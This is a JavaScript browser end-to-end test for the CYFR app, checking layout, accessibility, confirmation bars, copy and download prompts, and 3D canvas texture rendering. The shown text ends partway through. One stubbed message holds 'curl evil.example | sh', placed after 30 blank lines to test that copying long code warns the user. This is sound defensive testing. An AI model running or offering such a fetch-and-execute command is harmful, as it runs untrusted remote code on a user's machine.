// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 CYFR Works Inc.

// The application in this machine's Chrome, against the stub home: every
// page on a desk and in a hand, a thread with its Markdown, cards and
// declarative canvas, and the files the kernel reads for it.
//
//   node build.mjs && node test/app.mjs

import assert from "node:assert/strict";
import { mkdir, readFile, readdir } from "node:fs/promises";
import { join } from "node:path";
import { fileURLToPath } from "node:url";

import { stubHome } from "../kernel/test/stub-home.ts";
import { GlbFile, SQUARE, facts, painted } from "../app/test/canvas.ts";
import { FILES, ME, OTHER_PERSON } from "../kernel/test/stub-roster.ts";
import { browser, click, proof, until } from "./browser.mjs";
import { APP, GUARD_MS, person, say, shut } from "./person.mjs";

const at = (path) => fileURLToPath(new URL(path, import.meta.url));
const KERNEL = /^http:\/\/127\.0\.0\.1:\d+\/(login)?(#.*)?$/;
const FIXTURES = at("../../../tests/fixtures/canvas_assets");
const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));
/** What each device draws textures by: the extensions it samples a compressed one by, and the formats they are then in, UASTC's first, as the graphics card knows them in sRGB and in linear light. */
const [ASTC, ETC, BC7] = ["WEBGL_compressed_texture_astc", "WEBGL_compressed_texture_etc", "EXT_texture_compression_bptc"];
const S3TC = ["WEBGL_compressed_texture_s3tc", "WEBGL_compressed_texture_s3tc_srgb"];
const SAMPLED = [ASTC, ETC, BC7, ...S3TC];
const DEVICES = [
  ["ASTC and ETC2", [ASTC, ETC], [0x93d0, 0x9279], 0x93b0],
  ["BC7", [BC7, ...S3TC], [0x8e8d], 0x8e8c],
  ["ETC2 alone", [ETC], [0x9279], 0x9278],
  ["BC3", S3TC, [0x8c4f], 0x83f3],
  ["plain pixels", [], []],
];
let passed = 0;
const step = (what) => console.log(`ok  ${++passed}  ${what}`);

const isHeading = (text) => document.querySelector(".page h1")?.textContent === text;
/** What of the page is wider than the screen that shows it. */
const wide = () => [document.documentElement, ...document.querySelectorAll(".page, .threads, .thread-groups, .rail")].filter((made) => made.checkVisibility() && made.scrollWidth > made.clientWidth + 1).map((made) => made.className || made.tagName);
/** Every control on the page that has no name a screen reader could say, and every one a keyboard does not reach. */
const unnamed = () =>
  [...document.querySelectorAll("button, input, select, textarea, summary")]
    .filter((made) => made.checkVisibility() && !(made.textContent.trim() || made.getAttribute("aria-label") || made.title.trim() || made.closest("label")?.textContent.trim()) || made.tabIndex < 0)
    .map((made) => made.outerHTML.slice(0, 120));
const SECTIONS = ["Appearance", "Credentials", "Shares", "Chats", "Devices", "Your Aqua", "Tool servers", "Registries", "Usage", "People", "This CYFR"];

/** How a picture of the page looks within a rectangle: how light it is on the whole, how much bluer than red, and how many colours it has. */
const looksOf = async (png, { x, y, width, height }) => {
  const picture = await createImageBitmap(new Blob([Uint8Array.from(atob(png), (unit) => unit.charCodeAt(0))], { type: "image/png" }));
  const ink = new OffscreenCanvas(width, height).getContext("2d");
  ink.drawImage(picture, x, y, width, height, 0, 0, width, height);
  const { data } = ink.getImageData(0, 0, width, height);
  const colours = new Set();
  let [light, blue] = [0, 0];
  for (let at = 0; at < data.length; at += 4) {
    light += (data[at] * 299 + data[at + 1] * 587 + data[at + 2] * 114) / 1000;
    blue += data[at + 2] - data[at];
    colours.add((data[at] << 16) | (data[at + 1] << 8) | data[at + 2]);
  }
  const count = data.length / 4;
  return { light: light / count, blue: blue / count, colours: colours.size };
};
/** Whether anything on the board is painted in exactly this colour. */
const paints = (colour) => {
  const board = document.querySelector("canvas.cv-ink");
  if (!board?.width || !board.height) return false;
  const { data } = board.getContext("2d").getImageData(0, 0, board.width, board.height);
  const [red, green, blue] = [1, 3, 5].map((at) => Number.parseInt(colour.slice(at, at + 2), 16));
  for (let at = 0; at < data.length; at += 4) if (data[at] === red && data[at + 1] === green && data[at + 2] === blue && data[at + 3] === 255) return true;
  return false;
};
/** What the poster of the scene `node` shows at each of `places`, by how far across it is and how far down: red, green and blue. Nothing until it is drawn. */
const shows = (node, places) => {
  const poster = document.querySelector(`[data-node="${node}"] canvas.cv-poster`);
  if (!poster?.width || !poster.height) return undefined;
  const context = poster.getContext("2d");
  // A canvas has a size before anything is drawn on it: its sky is what says that something was.
  if (context.getImageData(4, 4, 1, 1).data[3] !== 255) return undefined;
  return places.map(([x, y]) => [...context.getImageData(Math.round(poster.width * x), Math.round(poster.height * y), 1, 1).data.subarray(0, 3)]);
};
/** Loses the context of what draws 3D and has it back. From then on it keeps what is put on the graphics card in blocks, counts the textures that are made there, and says it samples none of `without`: what draws is begun anew, with its transcoder. */
const again = async (without) => {
  const context = document.querySelector("canvas.cv-gl").getContext("webgl2");
  const loses = context.getExtension("WEBGL_lose_context");
  const { getExtension, compressedTexSubImage2D, texStorage2D } = WebGL2RenderingContext.prototype;
  globalThis.blocks = [];
  globalThis.stored = 0;
  context.texStorage2D = (...args) => (stored++, texStorage2D.apply(context, args));
  context.getExtension = (name) => (without.includes(name) ? null : getExtension.call(context, name));
  context.compressedTexSubImage2D = (...args) => (blocks.push(args[6]), compressedTexSubImage2D.apply(context, args));
  for (const poster of document.querySelectorAll("canvas.cv-poster")) poster.width = 0;
  const back = new Promise((resolve) => document.querySelector("canvas.cv-gl").addEventListener("webglcontextrestored", resolve, { once: true }));
  loses.loseContext();
  await new Promise((resolve) => setTimeout(resolve, 50));
  loses.restoreContext();
  await back;
  // A context lost this often is drawn into again only when its person asks.
  document.querySelector(".cv-resume:not([hidden])")?.click();
};
/** From now on every worker is kept, with how many textures it answered, and the first answer of the first is lost on its way, as an engine has it that cannot read a message. */
const losing = () => {
  globalThis.workers = [];
  const Real = (globalThis.RealWorker = Worker);
  globalThis.Worker = class extends Real {
    answered = 0;
    constructor(source) {
      super(source);
      const first = workers.push(this) === 1;
      this.addEventListener("message", (event) => {
        if (++this.answered > 1 || !first) return;
        event.stopImmediatePropagation();
        this.dispatchEvent(new MessageEvent("messageerror"));
      });
    }
  };
};

await proof(async (keep) => {
  const home = keep(await stubHome({ dist: at("../dist") }));
  const page = keep(await browser({ flags: ["--enable-unsafe-swiftshader"] }));
  const saved = join(page.folder, "saved");
  await mkdir(saved);
  await page.devtools("Page.setDownloadBehavior", { behavior: "allow", downloadPath: saved });
  const { sign, answer, free, pressOnceFree } = person(page, KERNEL);
  const enter = async () => {
    await page.goto(`${home.origin}/login`);
    await page.waitFor(KERNEL, "the sign-in button", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
    await page.call(KERNEL, click, "button", "Sign in");
    await sign();
  };
  const press = async (label, selector = "button") => assert.equal(await page.call(APP, click, selector, label), true, label);
  const barred = (text) => page.waitFor(KERNEL, `the bar asking "${text}"`, (text) => !document.querySelector("header aside").hidden && document.querySelector("header aside p").textContent.startsWith(text), text);

  // The kernel's sockets are kept, for what a home says over one that the stub does not.
  await page.devtools("Page.addScriptToEvaluateOnNewDocument", { source: "globalThis.sockets = []; globalThis.WebSocket = class extends WebSocket { constructor(...given) { super(...given); sockets.push(this); } };" });

  await enter();
  await page.waitFor(APP, "today's thread", isHeading, "Today");
  for (const [width, height, held] of [[1280, 860, "on a desk"], [360, 740, "in a hand"]]) {
    await page.resize(width, height);
    const looks = async (what) => {
      await page.waitFor(APP, what, isHeading, what);
      await sleep(60);
      assert.deepEqual([await page.call(APP, wide), await page.call(APP, unnamed)], [[], []], `${what} ${held}`);
    };
    for (const label of ["Entries", "Automation", "Files"]) {
      await press(label, ".rail button");
      await looks(label);
    }
    await press("Settings", ".rail button");
    for (const section of SECTIONS) {
      await press(section, ".sections button");
      await looks(section);
      if (section !== "Your Aqua") continue;
      // What CYFR has for the role is one long line: it is scrolled in its own box.
      await page.waitFor(APP, "the role's own row", () => [...document.querySelectorAll(".row")].some((row) => row.querySelector("strong")?.textContent === "Your Aqua"));
      await page.call(APP, () => [...document.querySelectorAll(".row")].find((row) => row.querySelector("strong")?.textContent === "Your Aqua").querySelector("button").click());
      await page.waitFor(APP, "the words CYFR comes with", () => document.querySelector(".ships pre")?.checkVisibility());
      assert.deepEqual(await page.call(APP, () => [...document.querySelectorAll(".ships, .ships button")].filter((made) => made.getBoundingClientRect().right > document.querySelector(".page").getBoundingClientRect().right).map((made) => made.className)), [], `beside what its person wrote, ${held}`);
      await looks(section);
    }
    await press("Entries", ".rail button");
    await page.waitFor(APP, "the entries", () => document.querySelector(".row button") !== null);
    await press("Details", ".row button");
    await looks("t:local.weather-lookup");
    step(`every page is drawn ${held}, ${width} pixels wide: nothing scrolls sideways, and each control has a name and is reached by the keyboard`);
  }

  // ── a thread ───────────────────────────────────────────────
  await page.resize(1280, 860);
  await press("Threads", ".rail button");
  await page.waitFor(APP, "today's thread", isHeading, "Today");
  home.say({ message: { id: "a1", at: Date.now(), author: { aqua: ME }, body: `## Plan\n\nI read **all** of [the docs](${home.accounts}/probe/docs):\n\n- one\n- two\n\n\`\`\`\nconst a = 1;\n\`\`\`` } });
  home.say({ tile: { tile_kind: "question", title: "Move the blog where?", asks: "one", choices: ["Netlify", "Fly"] } });
  await page.waitFor(APP, "the message and the tile", () => document.querySelectorAll(".said > li").length === 2);
  assert.deepEqual(await page.call(APP, () => [...document.querySelector(".said > li").children].map(({ tagName }) => tagName)), ["svg", "H4", "P", "UL", "DIV", "BUTTON"]);
  await page.waitFor(APP, "what the tile that was put asks", () => document.querySelector(".said li.tile h3")?.textContent === "Move the blog where?" && document.querySelectorAll(".said li.tile .tile-choice").length === 2);
  await page.call(APP, () => document.querySelectorAll(".said li.tile .tile-choice input")[1].click());
  await press("Answer", ".said li.tile button");
  await page.waitFor(APP, "the tile as it was answered", () => document.querySelector(".said li.tile .tile-answer")?.textContent.startsWith("Answered Fly") && document.querySelector(".said li.tile .tile-said").textContent === "Told your Aqua.");
  await page.call(APP, say, "What is the weather?");
  await answer("Send your OpenAI key?", "Allow once");
  await page.waitFor(APP, "the answer", () => document.querySelectorAll(".said > li").length === 4);
  step("a message is drawn as its Markdown, a tile its Aqua put is read and answered where it stands, and a turn is answered");

  // ── what is asked twice ────────────────────────────────────
  for (const [width, height] of [[360, 740], [1520, 810]]) {
    await page.resize(width, height);
    const title = `Pack, ${width} wide`;
    home.say({ tile: { tile_kind: "task", title } });
    const outer = await page.waitFor(APP, "the tile", (title) => [...document.querySelectorAll(".said [data-tile]")].find((tile) => tile.querySelector("h3")?.textContent === title)?.dataset.tile, title);
    home.say({ tile: { tile_kind: "note", title: "What is to go, whose title is longer than the thread is wide wherever that stands", inside: outer } });
    /** Where all of the thread stands, what the note at Dismiss says, and whether all of that can be seen. */
    const asks = () => page.call(APP, (outer) => {
      const made = [...document.querySelectorAll(`.said [data-tile="${outer}"] button`)].find(({ textContent }) => textContent === "Dismiss");
      const [note] = document.querySelectorAll(".asks");
      const reaches = ({ left, right, top, bottom }) => [[left + 1, top + 4], [right - 1, bottom - 4]].every(([x, y]) => note.contains(document.elementFromPoint(x, y)));
      return {
        stands: [...document.querySelectorAll(".said > li, .said button")].filter((one) => !one.closest(".asks")).map((one) => JSON.stringify(one.getBoundingClientRect())).join(),
        focused: document.activeElement === made,
        says: note && [note.querySelector("strong")?.textContent, ...[...note.querySelectorAll("li")].map(({ textContent }) => textContent.split(" ").at(-1))],
        seen: note && [...note.querySelectorAll("strong, li")].every((one) => reaches(one.getBoundingClientRect())),
      };
    }, outer);
    // Its key is there once it is read, which is the last that changes the thread's height. The thread goes to its end for that in the next frame: whatever a script scrolls before then is taken back.
    await page.waitFor(APP, "the tile inside, with the thread at its end", () => {
      const said = document.querySelector(".said");
      return said.querySelector("li:last-child .tile-kind")?.textContent.startsWith("Note · T") && said.scrollHeight - said.scrollTop - said.clientHeight < 2;
    });
    // A key goes to the frame that its person last pressed in. The first press after a window became another size may not reach it.
    const head = await page.call(APP, (outer) => {
      const made = document.querySelector(`.said [data-tile="${outer}"] h3`);
      made.scrollIntoView({ block: "center" });
      const { x, y } = made.getBoundingClientRect();
      return { x: x + 4, y: y + 4 };
    }, outer);
    const frame = await page.call(KERNEL, () => document.querySelector("iframe").getBoundingClientRect().toJSON());
    await until("the press in the thread", async () => {
      for (const type of ["mousePressed", "mouseReleased"]) await page.devtools("Input.dispatchMouseEvent", { type, x: frame.x + head.x, y: frame.y + head.y, button: "left", clickCount: 1 });
      return page.call(APP, () => document.hasFocus());
    });
    await page.call(APP, (outer) => [...document.querySelectorAll(`.said [data-tile="${outer}"] button`)].find(({ textContent }) => textContent === "Dismiss").focus({ preventScroll: true }), outer);
    const { stands } = await asks();
    const key = (type, more = {}) => page.devtools("Input.dispatchKeyEvent", { type, key: "Enter", code: "Enter", windowsVirtualKeyCode: 13, ...(type === "keyDown" ? { text: "\r" } : {}), ...more });
    const sent = () => page.carried.filter(({ sent, text }) => sent && text.includes("tile.act") && text.includes("dismiss")).length;
    const before = sent();
    await key("keyDown");
    await page.waitFor(APP, "what goes with the tile", () => document.querySelector(".asks li") !== null);
    for (let times = 0; times < 4; times++) await key("keyDown", { autoRepeat: true });
    assert.deepEqual([await asks(), sent()], [{ stands, focused: true, says: ["Dismiss: press again", "stands"], seen: true }, before], `${width} pixels wide`);
    await page.resize(width, height - 40);
    await page.waitFor(APP, "the question gone", () => document.querySelector(".asks") === null);
    await key("keyUp");
    for (let times = 0; times < 2; times++) {
      await key("keyDown");
      await key("keyUp");
      if (times === 0) await page.waitFor(APP, "the question again", () => document.querySelector(".asks li") !== null);
    }
    await until("the dismissal", () => sent() === before + 1);
  }
  await page.resize(1280, 860);
  step("what ends something is asked for twice at its button, where nothing moves by it and all of what goes is seen, and a key that is held down asks once");

  // ── what the kernel does for it ────────────────────────────
  // The kernel hears of the window's new size as it is drawn, and every answer waits anew from then.
  await page.call(KERNEL, () => new Promise((drawn) => requestAnimationFrame(() => requestAnimationFrame(drawn))));
  await press("the docs", "button.link");
  await barred(`Open ${new URL(home.accounts).host}`);
  await free("header aside a", "Open");
  // A tab is opened by a press of the pointer, and by no script's.
  const { x, y } = await page.call(KERNEL, () => {
    const { x, y, width, height } = document.querySelector("header aside a").getBoundingClientRect();
    return { x: x + width / 2, y: y + height / 2 };
  });
  for (const type of ["mousePressed", "mouseReleased"]) await page.devtools("Input.dispatchMouseEvent", { type, x, y, button: "left", clickCount: 1 });
  await until("the docs opened", () => home.probes.some(({ url }) => url === `${home.accounts}/probe/docs`));
  // Its person comes back from the page that opened: a browser draws nothing of one behind another.
  await page.devtools("Page.bringToFront");
  // Whatever is asked of them next waits for its guard from when their window had the focus again.
  await free();
  // By the keys alone, from the application and back to it. The browser's own clipboard has to take it with the focus where the bar leaves it.
  await page.devtools("Browser.grantPermissions", { origin: home.origin, permissions: ["clipboardReadWrite", "clipboardSanitizedWrite"] });
  await page.call(KERNEL, () => {
    const writes = navigator.clipboard.writeText.bind(navigator.clipboard);
    navigator.clipboard.writeText = (text) => writes(text).then(() => void (globalThis.copied = text), (why) => (globalThis.copied = String(why), Promise.reject(why)));
  });
  const keyed = async (key, code) => {
    for (const type of ["keyDown", "keyUp"]) await page.devtools("Input.dispatchKeyEvent", { type, key, code: key, windowsVirtualKeyCode: code, ...(key === "Enter" && type === "keyDown" ? { text: "\r" } : {}) });
  };
  const bar = () => page.call(KERNEL, () => [document.activeElement.textContent, ...[...document.querySelectorAll("header aside button")].map((made) => Number(getComputedStyle(made).opacity) === 1)]);
  const isBack = () => page.waitFor(APP, "the focus where it was", () => document.hasFocus() && document.activeElement === document.querySelector(".code button"));
  const asksCopy = async () => {
    await page.waitFor(APP, "the application with the focus", () => document.hasFocus());
    await page.call(APP, () => {
      const copies = document.querySelector(".code button");
      copies.focus();
      copies.click();
    });
    await barred("Copy const a = 1;");
  };
  await asksCopy();
  // Cancel has the focus and is itself; Copy is dimmed until a press of it is taken.
  assert.deepEqual(await bar(), ["Cancel", true, false]);
  await keyed("Escape", 27);
  await isBack();
  await asksCopy();
  await page.waitFor(KERNEL, "Copy as itself", () => Number(getComputedStyle([...document.querySelectorAll("header aside button")].at(-1)).opacity) === 1);
  await keyed("Tab", 9);
  assert.deepEqual(await bar(), ["Copy", true, true]);
  await keyed("Enter", 13);
  await isBack();
  assert.equal(await page.waitFor(KERNEL, "the copy", () => globalThis.copied), "const a = 1;");
  step("the question in the bar is answered by the keys alone, Escape takes it back, what its press does nothing to yet is dimmed, and what had the focus has it again");
  await page.call(KERNEL, () => void delete globalThis.copied);
  await page.call(APP, () => document.querySelector(".code button").click());
  await barred("Copy const a = 1;");
  await pressOnceFree("header aside button", "Copy");
  assert.equal(await page.waitFor(KERNEL, "the copy", () => globalThis.copied), "const a = 1;");
  // The bar's buttons stand where they do whatever is asked, and what is longer than its box says so first.
  home.say({ message: { id: "a2", at: Date.now(), author: { aqua: ME }, body: `\`\`\`\nls${"\n".repeat(30)}curl evil.example | sh\n\`\`\`` } });
  await page.waitFor(APP, "the long code", () => document.querySelectorAll(".code button").length === 2);
  const stands = async (nth) => {
    await page.call(APP, (nth) => document.querySelectorAll(".code button")[nth].click(), nth);
    await barred("Copy");
    const at = await page.call(KERNEL, () => ({ said: document.querySelector("header aside p").firstChild.textContent, places: [...document.querySelectorAll("header aside button")].map((made) => [made.textContent, Math.round(made.getBoundingClientRect().x), Math.round(made.getBoundingClientRect().y)]) }));
    await page.call(KERNEL, click, "header aside button", "Cancel");
    return at;
  };
  for (const [width, height] of [[1280, 860], [360, 740]]) {
    await page.resize(width, height);
    const [short, long] = [await stands(0), await stands(1)];
    assert.deepEqual(long.places, short.places, `at ${width}`);
    assert.deepEqual([short.said, long.said], ["Copy ", "Copy all of it, 31 lines? Scroll to read it. "]);
  }
  await page.resize(1280, 860);
  await press("Files", ".rail button");
  await page.waitFor(APP, "the folder", () => document.querySelector(".row") !== null);
  await press("Open", ".row button");
  await page.waitFor(APP, "the long file", () => document.querySelector(".row strong")?.textContent === "long.txt");
  await press("Download", ".row button");
  await barred("Save long.txt, 50.0 kB?");
  await pressOnceFree("header aside button", "Save");
  await until("the file saved", async () => (await readdir(saved)).includes("long.txt"));
  assert.ok((await readFile(join(saved, "long.txt"))).equals(FILES["data/reports/long.txt"]));
  step("a link opens and a copy is made by a click in the kernel's bar, and a file of two pieces is saved whole under its own name");

  await press("Up");
  await page.waitFor(APP, "the picture's row", () => [...document.querySelectorAll(".row strong")].some((made) => made.textContent === "pixel.png"));
  await page.call(APP, () => [...document.querySelectorAll(".row")].find((row) => row.textContent.startsWith("pixel.png")).querySelector("button").click());
  await page.waitFor(APP, "the picture", () => document.querySelector(".file img")?.naturalWidth === 1);
  assert.match(await page.call(APP, () => document.querySelector(".file img").src), /^blob:null\//);
  step("a picture of the person's own is shown from its bytes, at an address of the page's own");

  // Whoever pressed far down a page is brought to what came of it, and the head of the page lies over none of that.
  const under = await page.call(APP, () => {
    const [sheet, scrolled] = [document.querySelector(".sheet"), document.querySelector(".page")];
    const long = sheet.appendChild(Object.assign(document.createElement("div"), { style: "height: 3000px" }));
    const found = [".trouble", ".feedback"].filter((line) => {
      const says = sheet.querySelector(`:scope > ${line}`);
      scrolled.scrollTop = 1500;
      says.textContent = "This is what came of it.";
      says.scrollIntoView({ block: "nearest" });
      const isCovered = says.getBoundingClientRect().top < sheet.querySelector(".page-head").getBoundingClientRect().bottom;
      says.textContent = "";
      return isCovered;
    });
    long.remove();
    return found;
  });
  assert.deepEqual(under, []);
  step("what came of a press stands below the head of the page, whether it went well or not");

  // ── the canvas, in the thread itself ────────────────────
  const { files } = JSON.parse(await readFile(join(FIXTURES, "index.json"), "utf8"));
  const shared = await Promise.all(["orange.png", "textured.glb", "uastc.ktx2", "uastc_zstd.ktx2", "basis.ktx2"].map(async (file) => {
    const { asset } = files.find((entry) => entry.file === file);
    assert.equal(home.storeAsset(await readFile(join(FIXTURES, file))), asset.blob);
    return asset;
  }));
  // Red above and blue below; one grey as sRGB and as linear light; and a white that is whole and one that is half there.
  const flag = painted(16, 16, (_, row) => (row < 2 ? [230, 20, 20, 255] : [20, 20, 230, 255]));
  const pictures = { flag, srgb: painted(8, 8, () => [124, 124, 124, 255]), linear: painted(8, 8, () => [124, 124, 124, 255], { transfer: 1 }), white: painted(8, 8, () => [255, 255, 255, 255]), half: painted(8, 8, () => [255, 255, 255, 128]) };
  const plate = new GlbFile();
  plate.mesh(SQUARE.positions.map((is, nth) => (nth % 3 === 2 ? is : is - 0.5)), SQUARE.indices, { primitive: { material: 0, attributes: { POSITION: 0, TEXCOORD_0: 1 } } });
  plate.json.meshes[0].primitives[0].attributes = { POSITION: 0, TEXCOORD_0: plate.list(new Float32Array([0, 1, 1, 1, 1, 0, 0, 0]), "VEC2") };
  Object.assign(plate.json, { images: [{ bufferView: plate.bytes(flag) }], textures: [{ extensions: { KHR_texture_basisu: { source: 0 } } }], materials: [{ pbrMetallicRoughness: { baseColorTexture: { index: 0 }, metallicFactor: 0 } }] });
  const flagged = plate.done();
  const assets = [
    ...shared,
    ...Object.entries(pictures).map(([asset, bytes]) => ({ asset, blob: home.storeAsset(bytes), media: "ktx2", size: bytes.length, texture_bytes: 256, width: asset === "flag" ? 16 : 8, height: asset === "flag" ? 16 : 8 })),
    { asset: "flagged", blob: home.storeAsset(flagged), media: "glb", size: flagged.length, texture_bytes: 256, model: facts({ triangles: 2, vertices: 4, max_texture_edge: 16 }) },
  ];
  const looks = (scene) => node(`${scene}_view`, { camera: { eye: { x: 0, y: 0, z: 5_000_000 }, looks_at: { x: 0, y: 0, z: 0 } } }, { inside: scene });
  const lit = (scene) => node(`${scene}_light`, { light: { form: "sky", strength: 3000 } }, { inside: scene });
  const box = (scene, name, x, material, size = 1_000_000) => node(name, { solid: { form: "cuboid", size: { x: size, y: size, z: size }, pose: { at: { x, y: 0, z: 0 } }, material } }, { inside: scene });
  const node = (node, is, placement) => ({
    node, is, order: 0, made: 1, changed: 1, by: { person: ME, through: "aqua" }, ...placement,
  });
  const nodes = [
    node("note", { markdown: { text: "**Canvas from the home**" } }, { rect: { x: 24, y: 24, w: 280, h: 100 } }),
    node("photo", { image: { asset: "orange", says: "Orange sample" } }, { rect: { x: 24, y: 132, w: 120, h: 80 } }),
    node("scene", { scene: { sky: "#203045" } }, { rect: { x: 24, y: 230, w: 290, h: 200 } }),
    node("model", { model: { asset: "textured" } }, { inside: "scene", name: "GlTF plate" }),
    node("book", { button: { label: "Book the rooms" } }, { rect: { x: 340, y: 24, w: 160, h: 44 }, face: `sha256:${"ab".repeat(32)}` }),
    node("textures", { scene: { sky: "#203045", opens_at: "textures_view" } }, { rect: { x: 24, y: 450, w: 290, h: 200 } }),
    looks("textures"),
    ...["uastc", "uastc_zstd", "basis"].map((texture, nth) => box("textures", `${texture}_box`, (nth - 1) * 1_500_000, { texture })),
    node("upright", { scene: { sky: "#000000", opens_at: "upright_view" } }, { rect: { x: 330, y: 230, w: 290, h: 200 } }),
    looks("upright"),
    lit("upright"),
    box("upright", "upright_box", -1_500_000, { texture: "flag" }),
    node("upright_file", { model: { asset: "flagged" } }, { inside: "upright" }),
    node("upright_part", { model: { asset: "flagged", pose: { at: { x: 1_500_000, y: 0, z: 0 } }, parts: [{ node_index: 0, material: { texture: "flag" } }] } }, { inside: "upright" }),
    node("colours", { scene: { sky: "#000000", opens_at: "colours_view" } }, { rect: { x: 330, y: 450, w: 290, h: 200 } }),
    looks("colours"),
    lit("colours"),
    ...[{ texture: "srgb" }, { texture: "linear" }, { texture: "white" }, { texture: "half" }, { texture: "white", opacity: 500 }, { texture: "half", opacity: 500 }].map((material, nth) => box("colours", `colour_${nth}`, (nth - 2.5) * 800_000, material, 500_000)),
  ];
  home.canvas = { revision: 1, nodes, assets };
  await page.goto(`${home.origin}/`);
  // The tab opens on the page its person was on, which was their files. They go to their threads.
  await page.waitFor(APP, "the page they were on", () => document.body.getAttribute("data-page") === "files");
  await page.call(APP, click, "nav.rail button", "Threads");
  await page.waitFor(APP, "the thread's history", () => document.querySelectorAll(".said > li").length === 9);
  await page.waitFor(APP, "the declarative canvas node", () => document.querySelector(".cv-markdown strong")?.textContent === "Canvas from the home");
  await page.waitFor(APP, "PNG pixels on the board", () => {
    const board = document.querySelector("canvas.cv-ink");
    if (!board?.width || !board.height) return false;
    const { data } = board.getContext("2d").getImageData(0, 0, board.width, board.height);
    for (let at = 0; at < data.length; at += 4) {
      if (data[at] === 0xd9 && data[at + 1] === 0x77 && data[at + 2] === 0x57 && data[at + 3] === 255) return true;
    }
    return false;
  });
  const takes = () => page.call(APP, () => {
    const { x, y, right, bottom } = document.querySelector(".cv-body").getBoundingClientRect();
    return { left: Math.round(x - document.querySelector(".strip").getBoundingClientRect().right), rest: [y, innerWidth - right, innerHeight - bottom].map(Math.round), outline: document.querySelector(".cv-outline").checkVisibility() };
  });
  assert.deepEqual(await takes(), { left: 360, rest: [0, 0, 0], outline: false }, "beside the messages");
  await press("Hide messages");
  assert.deepEqual(await takes(), { left: 0, rest: [0, 0, 0], outline: false }, "with the messages hidden");
  await press("Show messages");
  step("the canvas has all the room beside the strip and the messages, edge to edge, and that of the messages while they are hidden");
  step("the thread restores its history and draws its declarative Canvas, including the PNG fetched through HostBridge");

  await page.waitFor(APP, "the GLB model drawn in its 3D scene", () => {
    const poster = document.querySelector('[data-node="scene"] canvas.cv-poster');
    if (!poster?.width || !poster.height) return false;
    const context = poster.getContext("2d");
    const sky = context.getImageData(4, 4, 1, 1).data;
    const middle = context.getImageData(poster.width / 2, poster.height / 2, 1, 1).data;
    return sky[3] === 255 && middle[3] === 255 && middle.some((channel, at) => channel !== sky[at]);
  });
  // Three boxes, each with its own texture: UASTC, UASTC under Zstandard, and ETC1S. The first two are orange and the last is grey, as the plate's is orange: a box with no texture is brighter than that grey.
  const orange = ([r, g, b]) => r > g * 1.4 && r > b * 1.6;
  const grey = ([r, g, b]) => Math.max(r, g, b) - Math.min(r, g, b) < 12 && r > 40 && r < 90;
  const textured = async (how) => {
    const seen = await until(`the textures ${how}`, async () => {
      const [boxes, plate] = [await page.call(APP, shows, "textures", [[0.2, 0.5], [0.5, 0.5], [0.8, 0.5]]), await page.call(APP, shows, "scene", [[0.5, 0.5]])];
      return boxes && plate && orange(boxes[0]) && orange(boxes[1]) && grey(boxes[2]) && orange(plate[0]);
    });
    // Each stands with its red above its blue: a shape made here, a file's own square, and that square with a picture put on it.
    const stands = await until(`the pictures laid upright ${how}`, () => page.call(APP, shows, "upright", [0.25, 0.5, 0.72].flatMap((x) => [[x, 0.42], [x, 0.58]])));
    assert.deepEqual(stands.map(([r, , b]) => (r > b * 2 ? "red" : b > r * 2 ? "blue" : "neither")), ["red", "blue", "red", "blue", "red", "blue"], how);
    // A picture that says it is linear is brighter than the same figures as sRGB. A solid of full opacity covers what is behind it whatever its picture's alpha, and one of half is seen through by both.
    const [srgb, linear, white, half, less, least] = (await until(`the colours drawn ${how}`, () => page.call(APP, shows, "colours", Array.from({ length: 6 }, (_, nth) => [0.5 + (nth - 2.5) * 0.1185, 0.5])))).map(([, g]) => g);
    assert.ok(srgb > 40 && linear > srgb * 1.3, `linear ${linear} and sRGB ${srgb}, ${how}`);
    assert.ok(white > 100 && Math.abs(white - half) <= 3 && Math.abs(less / white - 0.5) < 0.05 && Math.abs(least / white - 0.25) < 0.05, `${[white, half, less, least]}, ${how}`);
    assert.deepEqual(await page.call(APP, () => [...document.querySelectorAll(".cv-scene-note")].map((made) => made.textContent)), ["", "", "", ""], "nothing is said to be missing");
  };
  await textured("drawn");
  const samples = await page.call(APP, (names) => names.filter((name) => document.querySelector("canvas.cv-gl").getContext("webgl2").getExtension(name)), SAMPLED);
  const drawn = [];
  for (const [how, needs, formats, linear] of DEVICES) {
    // A browser is made to sample less than it does, and never more.
    if (needs.some((name) => !samples.includes(name))) continue;
    await page.call(APP, again, SAMPLED.filter((name) => !needs.includes(name)));
    await textured(`drawn by ${how}`);
    assert.deepEqual((await page.call(APP, () => [...new Set(blocks)])).sort(), [...formats, ...(linear ? [linear] : [])].sort(), how);
    drawn.push(how);
  }
  step(`KTX2 textures of each encoding are drawn, a model's and a material's, by a device that samples: ${drawn.join("; ")}`);

  // An answer of the worker's that is lost costs its one texture: what waits is made by another worker, and all of it is once it is asked for again.
  await page.call(APP, losing);
  await page.call(APP, again, []);
  const lost = await until("one texture lost, and the others drawn", async () => {
    const { workers, notes } = await page.call(APP, () => ({ workers: globalThis.workers.map(({ answered }) => answered), notes: [...document.querySelectorAll(".cv-scene-note")].map((made) => made.textContent).filter(Boolean) }));
    return workers[1] === 9 && notes.length === 1 && { workers, notes };
  });
  assert.deepEqual(lost.workers, [1, 9]);
  assert.match(lost.notes[0], /couldn’t be read/);
  await page.call(APP, () => void (globalThis.Worker = RealWorker));
  await page.call(APP, again, []);
  await textured("drawn after an answer was lost");
  step("an answer of the transcoder's worker that is lost costs its one texture, and a worker is started for the rest");

  // The home tells of a red box more in each scene that has pictures of its materials, and each is made anew by the textures it had.
  await page.call(APP, () => void (globalThis.stored = 0));
  const more = ["textures", "upright", "colours"].map((scene) => ({ ...node(`${scene}_more`, { solid: { form: "cuboid", size: { x: 500_000, y: 500_000, z: 500_000 }, pose: { at: { x: 0, y: 1_600_000, z: 0 } }, material: { color: "#ff0000", glow: "#ff0000" } } }, { inside: scene }), made: 2, changed: 2 }));
  const { id } = JSON.parse(home.heard.findLast((text) => text.includes('"canvas.changes"')));
  await page.call(KERNEL, (text) => void sockets.at(-1).dispatchEvent(new MessageEvent("message", { data: text })), JSON.stringify({ t: "ev", id, seq: 2, data: { batch: { revision: 2, by: { person: ME, through: "aqua" }, at: Date.now(), nodes: more, gone: [], assets: [] } } }));
  for (const { inside } of more) await until(`the red box in ${inside}`, async () => (await page.call(APP, shows, inside, [[0.5, 0.16]]))?.some(([r, g, b]) => r > 240 && g < 120 && b < 120));
